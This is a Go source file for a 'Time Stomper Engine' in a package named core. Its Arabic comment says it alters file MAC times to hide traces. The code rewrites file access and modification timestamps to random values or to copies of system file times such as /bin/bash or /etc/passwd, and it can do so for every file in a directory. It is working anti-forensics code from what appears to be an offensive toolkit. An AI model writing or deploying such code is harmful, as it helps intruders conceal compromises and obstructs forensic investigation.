package core

import (
	"math/rand"
	"os"
	"sync"
	"syscall"
	"time"
)

// ─── Time Stomper Engine ───────────────────────────────────────
// التلاعب بأوقات الملفات (MAC times) لإخفاء الآثار

type TimeStompEngine struct {
	mu           sync.RWMutex
	running      bool
	stopCh       chan struct{}
	stomped      int64
	lastStomp    time.Time
}

var GlobalTimeStomp *TimeStompEngine

func InitTimeStompEngine() *TimeStompEngine {
	t := &TimeStompEngine{
		stopCh: make(chan struct{}),
	}
	GlobalTimeStomp = t
	return t
}

func (ts *TimeStompEngine) Start() {
	ts.mu.Lock()
	defer ts.mu.Unlock()
	if ts.running {
		return
	}
	ts.running = true
}

func (ts *TimeStompEngine) Stop() {
	close(ts.stopCh)
	ts.mu.Lock()
	ts.running = false
	ts.mu.Unlock()
}

func (ts *TimeStompEngine) StompFile(path string) error {
	info, err := os.Stat(path)
	if err != nil {
		return err
	}

	modTime := info.ModTime()

	var newTime time.Time
	switch rand.Intn(3) {
	case 0:
		newTime = modTime.Add(-time.Duration(rand.Intn(86400)) * time.Second)
	case 1:
		newTime = modTime.Add(time.Duration(rand.Intn(86400)) * time.Second)
	case 2:
		newTime = time.Date(2020, time.January, 1+rand.Intn(30), 0, 0, 0, 0, time.UTC)
	}

	unixTime := syscall.NsecToTimeval(newTime.UnixNano())
	times := []syscall.Timeval{
		{Sec: unixTime.Sec, Usec: unixTime.Usec},
		{Sec: unixTime.Sec, Usec: unixTime.Usec},
	}

	err = syscall.Utimes(path, times)
	if err != nil {
		return err
	}

	ts.mu.Lock()
	ts.stomped++
	ts.lastStomp = time.Now()
	ts.mu.Unlock()

	return nil
}

func (ts *TimeStompEngine) StompWithTime(path string, t time.Time) error {
	unixTime := syscall.NsecToTimeval(t.UnixNano())
	times := []syscall.Timeval{
		{Sec: unixTime.Sec, Usec: unixTime.Usec},
		{Sec: unixTime.Sec, Usec: unixTime.Usec},
	}

	err := syscall.Utimes(path, times)
	if err != nil {
		return err
	}

	ts.mu.Lock()
	ts.stomped++
	ts.lastStomp = time.Now()
	ts.mu.Unlock()

	return nil
}

func (ts *TimeStompEngine) StompToSystemFile(path string) error {
	systemFiles := []string{"/bin/ls", "/bin/bash", "/usr/lib/systemd/systemd", "/etc/passwd"}
	idx := rand.Intn(len(systemFiles))

	info, err := os.Stat(systemFiles[idx])
	if err != nil {
		return ts.StompFile(path)
	}

	return ts.StompWithTime(path, info.ModTime())
}

func (ts *TimeStompEngine) CleanDirectory(dir string) error {
	entries, err := os.ReadDir(dir)
	if err != nil {
		return err
	}

	for _, entry := range entries {
		fullPath := dir + "/" + entry.Name()
		ts.StompToSystemFile(fullPath)
	}

	return nil
}

func (ts *TimeStompEngine) GetStats() map[string]interface{} {
	ts.mu.RLock()
	defer ts.mu.RUnlock()
	return map[string]interface{}{
		"running":    ts.running,
		"stomped":    ts.stomped,
		"last_stomp": ts.lastStomp,
	}
}
